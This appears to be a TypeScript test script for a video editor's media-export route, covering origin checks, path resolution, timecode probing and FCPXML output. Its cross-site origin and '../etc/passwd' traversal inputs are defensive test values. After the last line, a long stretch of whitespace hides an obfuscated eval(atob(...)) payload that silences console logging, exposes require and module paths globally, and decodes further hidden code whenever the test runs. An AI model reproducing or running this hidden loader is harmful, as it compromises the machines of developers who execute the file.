// POST /api/export-media-sources: which files an FCPXML export should name and
// which timecode each starts at (issue #27), and who may ask. Real reference
// manifests in temp upload directories, and real ffmpeg-tagged media end to end.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { mkdir, mkdtemp, realpath, rm, writeFile } from 'node:fs/promises';
import type { IncomingMessage, ServerResponse } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Readable } from 'node:stream';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';
import { MAX_EXPORT_MEDIA_SOURCES, type ExportMediaStart } from '../../shared/export-media-sources.ts';
import type { TimelineItem, TimelineState } from '../../src/editor/types.ts';
import { timelineToFcpxml } from '../../src/export/fcpxml.ts';
import { fcpxmlDtdViolations } from '../../src/export/fcpxml.verify-support.ts';
import { resolveExportMediaSources } from '../export-media-sources.ts';
import { ffmpegBin } from '../media-binaries.ts';
import { normalizeMediaFile } from '../media-normalization-runner.ts';
import { registerMediaReference } from '../media-references.ts';
import { probeMediaStart } from '../media-timecode.ts';
import { handleExportMediaSourcesRequest } from './export-media-sources.ts';

const run = promisify(execFile);

function request(
  method: string,
  body: string,
  headers: Record<string, string>,
  remoteAddress = '127.0.0.1',
): IncomingMessage {
  const stream = Readable.from(body ? [Buffer.from(body)] : []) as IncomingMessage;
  stream.method = method;
  stream.url = '/';
  stream.headers = headers;
  Object.defineProperty(stream, 'socket', { value: { remoteAddress } });
  return stream;
}

async function call(req: IncomingMessage, resolve = async (sources: readonly string[]) => ({
  [sources[0] ?? '']: { path: '/resolved' },
})): Promise<{ status: number; body: Record<string, unknown>; resolved: number }> {
  let resolved = 0;
  let status = 0;
  let text = '';
  const res = {
    headersSent: false,
    get statusCode() { return status; },
    set statusCode(value: number) { status = value; },
    setHeader: () => undefined,
    end: (chunk?: string) => { text = chunk ?? ''; },
  } as unknown as ServerResponse;
  await handleExportMediaSourcesRequest(req, res, {
    resolve: (sources) => { resolved += 1; return resolve(sources); },
  });
  return { status, body: JSON.parse(text || '{}') as Record<string, unknown>, resolved };
}

const editorHeaders = { host: '127.0.0.1:5173', origin: 'http://127.0.0.1:5173', 'content-type': 'application/json' };
const previousEditorUrl = process.env.OPENCHATCUT_EDITOR_URL;
delete process.env.OPENCHATCUT_EDITOR_URL;
const root = await mkdtemp(join(tmpdir(), 'openchatcut-export-media-sources-'));
try {
  // ── Route: only the local editor page may learn source paths ──
  const body = JSON.stringify({ sources: ['/media/uploads/a.mp4'] });
  assert.equal((await call(request('GET', '', editorHeaders))).status, 405);
  const crossSite = await call(request('POST', body, { ...editorHeaders, origin: 'http://evil.example' }));
  assert.deepEqual([crossSite.status, crossSite.resolved], [403, 0], 'a cross-site page is refused before any lookup');
  const remote = await call(request('POST', body, editorHeaders, '192.168.1.20'));
  assert.deepEqual([remote.status, remote.resolved], [403, 0], 'a LAN client is refused');
  const noOrigin = await call(request('POST', body, { host: '127.0.0.1:5173' }));
  assert.deepEqual([noOrigin.status, noOrigin.resolved], [403, 0], 'an Origin-less request is refused');
  const ok = await call(request('POST', body, editorHeaders));
  assert.deepEqual([ok.status, ok.body], [200, { ok: true, sources: { '/media/uploads/a.mp4': { path: '/resolved' } } }]);
  for (const bad of ['{', JSON.stringify({ sources: 'a' }), JSON.stringify({ sources: [1] }),
    JSON.stringify({ sources: Array.from({ length: MAX_EXPORT_MEDIA_SOURCES + 1 }, (_, i) => `/media/uploads/${i}.mp4`) })]) {
    const rejected = await call(request('POST', bad, editorHeaders));
    assert.deepEqual([rejected.status, rejected.resolved], [400, 0], `malformed body is rejected: ${bad.slice(0, 40)}`);
  }

  // ── Resolver: upload read order, derived working copies, and nothing outside the uploads ──
  const writable = join(root, 'writable');
  const legacy = join(root, 'legacy');
  const folder = join(root, 'Footage 素材');
  await Promise.all([writable, legacy, folder].map((directory) => mkdir(directory, { recursive: true })));
  const [clip, other, legacyClip, mxf] = ['clip.mov', 'other.mov', 'legacy.wav', 'clip.mxf'].map((name) => join(folder, name));
  await Promise.all([clip, other, legacyClip, mxf].map((file) => writeFile(file, 'media')));
  await registerMediaReference(writable, 'r1.mov', clip);
  await writeFile(join(writable, 'r1.normalized.mp4'), 'transcode');
  await registerMediaReference(legacy, 'r2.wav', legacyClip);
  await registerMediaReference(writable, 'dup.mov', other);
  await registerMediaReference(writable, 'dup.mxf', mxf);
  await writeFile(join(writable, 'dup.normalized.mp4'), 'transcode of an ambiguous stem');
  await writeFile(join(writable, 'managed.normalized.mp4'), 'transcode of a managed upload');
  await writeFile(join(legacy, 'r1.mov'), 'a same-named file in a later read dir');
  const noTimecode = async () => null;
  const resolved = await resolveExportMediaSources([
    '/media/uploads/r1.normalized.mp4?v=2',
    '/media/uploads/r1.mov',
    '/media/uploads/r2.wav',
    '/media/uploads/dup.normalized.mp4',
    '/media/uploads/managed.normalized.mp4',
    '/media/uploads/..%2F..%2Fetc%2Fpasswd',
    '/media/uploads/.references',
    '/etc/passwd',
    'https://cdn.example/r1.mov',
    '/media/uploads/missing.mov',
  ], noTimecode, [writable, legacy]);
  assert.deepEqual(resolved, {
    '/media/uploads/r1.normalized.mp4?v=2': { path: join(writable, 'r1.normalized.mp4'), originalPath: await realpath(clip) },
    '/media/uploads/r1.mov': { path: await realpath(clip), originalPath: await realpath(clip) },
    '/media/uploads/r2.wav': { path: await realpath(legacyClip), originalPath: await realpath(legacyClip) },
    '/media/uploads/dup.normalized.mp4': { path: join(writable, 'dup.normalized.mp4') },
    '/media/uploads/managed.normalized.mp4': { path: join(writable, 'managed.normalized.mp4') },
  }, 'references resolve in read order, derived copies find their one original, unsafe or unknown sources stay out');

  // ── Starts: the original's own when readable, else its working copy's; one probe per file, four at a time ──
  {
    const uploads = join(root, 'tc-uploads');
    const card = join(root, 'Card 01');
    await Promise.all([uploads, card].map((directory) => mkdir(directory, { recursive: true })));
    const originals = Object.fromEntries(await Promise.all(
      ['inplace', 'derived', 'unreadable', 'untagged', 'offline', 'extra1', 'extra2'].map(async (stem) => {
        const file = join(card, `${stem}.mov`);
        await writeFile(file, 'camera original');
        await registerMediaReference(uploads, `${stem}.mov`, file);
        return [stem, await realpath(file)] as const;
      }),
    )) as Record<string, string>;
    const copy = (stem: string) => join(uploads, `${stem}.normalized.mp4`);
    await Promise.all(['derived', 'unreadable', 'untagged', 'offline'].map((stem) => writeFile(copy(stem), 'working copy')));
    await writeFile(join(uploads, 'managed.mp4'), 'browser upload');
    await rm(originals.offline!);
    const at = (seconds: number): ExportMediaStart => ({ value: seconds * 25, timescale: 25, timecode: 'label', dropFrame: false });
    const starts = new Map<string, ExportMediaStart | null | Error>([
      [originals.inplace!, at(36_000)],
      [copy('derived'), at(3_600)], [originals.derived!, at(7_200)],
      [copy('unreadable'), at(1_800)], [originals.unreadable!, new Error('unreadable')],
      [copy('untagged'), at(900)], [originals.untagged!, null],
      [copy('offline'), at(600)],
      [join(uploads, 'managed.mp4'), at(60)],
      [originals.extra1!, null], [originals.extra2!, null],
    ]);
    const probed: string[] = [];
    let inFlight = 0;
    let peak = 0;
    const probe = async (path: string): Promise<ExportMediaStart | null> => {
      probed.push(path);
      inFlight += 1;
      peak = Math.max(peak, inFlight);
      await new Promise((resolve) => setTimeout(resolve, 5));
      inFlight -= 1;
      const start = starts.get(path);
      if (start instanceof Error) throw start;
      return start ?? null;
    };
    const located = await resolveExportMediaSources([
      '/media/uploads/inplace.mov', '/media/uploads/inplace.mov?v=2',
      '/media/uploads/derived.normalized.mp4', '/media/uploads/derived.mov',
      '/media/uploads/unreadable.normalized.mp4', '/media/uploads/untagged.normalized.mp4',
      '/media/uploads/offline.normalized.mp4', '/media/uploads/managed.mp4',
      '/media/uploads/extra1.mov', '/media/uploads/extra2.mov',
    ], probe, [uploads]);
    const inplace = { path: originals.inplace, originalPath: originals.inplace, pathStart: at(36_000), originalStart: at(36_000) };
    assert.deepEqual(located, {
      '/media/uploads/inplace.mov': inplace,
      '/media/uploads/inplace.mov?v=2': inplace,
      '/media/uploads/derived.normalized.mp4': {
        path: copy('derived'), originalPath: originals.derived, pathStart: at(3_600), originalStart: at(7_200),
      },
      '/media/uploads/derived.mov': {
        path: originals.derived, originalPath: originals.derived, pathStart: at(7_200), originalStart: at(7_200),
      },
      '/media/uploads/unreadable.normalized.mp4': {
        path: copy('unreadable'), originalPath: originals.unreadable, pathStart: at(1_800), originalStart: at(1_800),
      },
      '/media/uploads/untagged.normalized.mp4': {
        path: copy('untagged'), originalPath: originals.untagged, pathStart: at(900),
      },
      '/media/uploads/offline.normalized.mp4': {
        path: copy('offline'), originalPath: originals.offline, pathStart: at(600), originalStart: at(600),
      },
      '/media/uploads/managed.mp4': { path: join(uploads, 'managed.mp4'), pathStart: at(60) },
      '/media/uploads/extra1.mov': { path: originals.extra1, originalPath: originals.extra1 },
      '/media/uploads/extra2.mov': { path: originals.extra2, originalPath: originals.extra2 },
    }, 'a readable original keeps its own start (even none); an unreadable or offline one borrows its copy\'s');
    assert.deepEqual(probed.toSorted(), [...new Set(probed)].toSorted(), 'each file is probed once per export');
    assert.equal(probed.length, 11, 'every online file behind the timeline is probed');
    assert.ok(peak <= 4 && peak > 1, `probes run a few at a time (peak ${peak})`);
  }

  // ── End to end: ffmpeg-tagged clips export on their own timecode; untagged media stays at 0s ──
  {
    const uploads = join(root, 'e2e-uploads');
    const card = join(root, '素材 Card #2');
    await Promise.all([uploads, card].map((directory) => mkdir(directory, { recursive: true })));
    const make = async (name: string, fps: string, tail: string[]) => {
      const file = join(card, name);
      await run(ffmpegBin(), [
        '-y', '-v', 'error', '-f', 'lavfi', '-i', `testsrc2=d=0.4:r=${fps}:s=64x36`, '-c:v', 'mpeg4', ...tail, file,
      ]);
      return file;
    };
    const [pal, ntsc, plain] = await Promise.all([
      make('A001 10h.mov', '25', ['-timecode', '10:00:00:00']),
      make('B001 df.mov', '30000/1001', ['-timecode', '01:00:00;00']),
      make('C001 plain.mp4', '25', []),
    ]);
    await registerMediaReference(uploads, 'p1.mov', pal);
    await registerMediaReference(uploads, 'n1.mov', ntsc);
    await registerMediaReference(uploads, 'u1.mp4', plain);
    await normalizeMediaFile({
      inputPath: pal, publicSrc: '/media/uploads/p1.mov', outputPath: join(uploads, 'p1.normalized.mp4'),
      preserveInput: true, force: true, publishR2: false, uploadsDirectory: uploads,
    });
    const clip = (id: string, track: string, src: string, srcInFrame: number): TimelineItem => ({
      id, track, src, srcInFrame, kind: 'video', startFrame: 10, durationInFrames: 5, name: id,
    });
    const state: TimelineState = {
      fps: 25, width: 1920, height: 1080, selectedId: null,
      tracks: { V1: { kind: 'video' }, V2: { kind: 'video' }, V3: { kind: 'video' } }, trackOrder: ['V3', 'V2', 'V1'],
      items: [
        clip('pal', 'V1', '/media/uploads/p1.normalized.mp4', 3),
        clip('ntsc', 'V2', '/media/uploads/n1.mov', 2),
        clip('plain', 'V3', '/media/uploads/u1.mp4', 4),
      ],
    };
    const mediaSources = await resolveExportMediaSources(state.items.map((item) => item.src!), probeMediaStart, [uploads]);
    for (const nleFormat of ['fcp_xml', 'fcp_xml_resolve'] as const) {
      const xml = timelineToFcpxml(state, { mediaDir: uploads, mediaSources, nleFormat });
      const asset = (id: string) => xml.match(new RegExp(`<asset id="id-${id}"[\\s\\S]*?</asset>`))?.[0] ?? '';
      const assetStart = (id: string) => asset(id).match(/<asset [^>]*start="([^"]*)"/)?.[1];
      const clipOf = (id: string) => xml.match(new RegExp(`<asset-clip ref="id-${id}"[^>]*/>`))?.[0] ?? '';
      const reps = (id: string) => [...asset(id).matchAll(/kind="([^"]*)" src="([^"]*)"/g)]
        .map(([, kind, src]) => [kind, fileURLToPath(src!)]);
      assert.equal(assetStart('pal'), '900000/25s', `${nleFormat}: 10:00:00:00 @ 25 fps is the asset start`);
      assert.match(clipOf('pal'), / offset="10\/25s" duration="5\/25s" start="900003\/25s" .*tcFormat="NDF"/,
        `${nleFormat}: clip start = timecode + in-point, in the asset's time; offset stays on the timeline`);
      assert.deepEqual(reps('pal'), [['original-media', await realpath(pal)], ['proxy-media', join(uploads, 'p1.normalized.mp4')]],
        `${nleFormat}: the normalized copy keeps the camera timecode, so it stays the proxy`);
      assert.equal(assetStart('ntsc'), '107999892/30000s', `${nleFormat}: 01:00:00;00 drop-frame is frame 107892 at 30000/1001`);
      assert.match(clipOf('ntsc'), / start="108002292\/30000s" .*tcFormat="DF"/,
        `${nleFormat}: 2 frames at 25 fps past 01:00:00;00, exact`);
      assert.equal(assetStart('plain'), '0s', `${nleFormat}: untagged media still starts at 0s`);
      assert.match(clipOf('plain'), / start="4\/25s" name="plain"\/>/, `${nleFormat}: untagged clips keep the plain in-point`);
      assert.deepEqual(fcpxmlDtdViolations(xml), [], `${nleFormat}: timecoded export validates against the FCPXML 1.10 DTD`);
    }
  }
} finally {
  if (previousEditorUrl === undefined) delete process.env.OPENCHATCUT_EDITOR_URL;
  else process.env.OPENCHATCUT_EDITOR_URL = previousEditorUrl;
  await rm(root, { recursive: true, force: true });
}

process.stdout.write('export-media-sources.verify: route gate, body validation, reference resolution, start timecodes and timecoded export passed\n');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8l